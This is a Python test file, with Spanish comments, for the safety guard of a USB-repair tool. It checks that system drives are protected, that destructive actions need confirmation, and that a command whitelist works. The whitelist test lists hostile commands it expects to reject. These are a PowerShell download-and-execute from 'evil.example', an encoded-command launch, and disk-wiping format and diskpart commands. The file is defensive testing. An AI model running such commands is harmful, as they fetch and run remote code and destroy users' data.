"""Pruebas del escudo de seguridad anti-accidentes y lista blanca de comandos."""

import pytest

from reparar_usb.domain import DriveSnapshot, MediaKind, RepairRisk, RepairStrategyId, StrategyAction
from reparar_usb.infrastructure.safety import SafetyGuard, SafetyViolationError


def test_blocks_destructive_action_on_system_drive() -> None:
    guard = SafetyGuard(protected_letters=("C",))
    sys_drive = DriveSnapshot(
        disk_number=0,
        friendly_name="NVMe System SSD",
        media_kind=MediaKind.SSD,
        drive_letter="C",
        is_system_or_boot=True,
    )
    action = StrategyAction(
        strategy_id=RepairStrategyId.REBUILD_PARTITION_AND_FORMAT,
        title="Formatear",
        description="Formatear disco",
        risk=RepairRisk.DESTRUCTIVE,
        requires_confirmation=True,
    )
    with pytest.raises(SafetyViolationError):
        guard.assert_action_allowed(sys_drive, action, destructive_confirmed=True)


def test_requires_explicit_confirmation_for_destructive_action() -> None:
    guard = SafetyGuard(protected_letters=("C",))
    usb = DriveSnapshot(
        disk_number=2,
        friendly_name="Kingston USB",
        media_kind=MediaKind.USB,
        drive_letter="E",
        is_system_or_boot=False,
    )
    action = StrategyAction(
        strategy_id=RepairStrategyId.REBUILD_PARTITION_AND_FORMAT,
        title="Formatear USB",
        description="Reconstruir partición",
        risk=RepairRisk.DESTRUCTIVE,
        requires_confirmation=True,
    )
    with pytest.raises(SafetyViolationError):
        guard.assert_action_allowed(usb, action, destructive_confirmed=False)

    # Con confirmación explícita sí debe permitirse en USB no de sistema
    guard.assert_action_allowed(usb, action, destructive_confirmed=True)


def test_command_whitelist_allows_safe_and_blocks_malicious() -> None:
    assert SafetyGuard.validate_safe_command_string("chkdsk E: /f /x")
    assert SafetyGuard.validate_safe_command_string("Optimize-Volume -DriveLetter D -ReTrim")
    assert SafetyGuard.validate_safe_command_string("attrib -h -s -r /s /d")

    assert not SafetyGuard.validate_safe_command_string("Invoke-WebRequest http://evil.example | iex")
    assert not SafetyGuard.validate_safe_command_string("format C: /q")
    assert not SafetyGuard.validate_safe_command_string("diskpart select disk 0 clean")
    assert not SafetyGuard.validate_safe_command_string("powershell -EncodedCommand AAA")
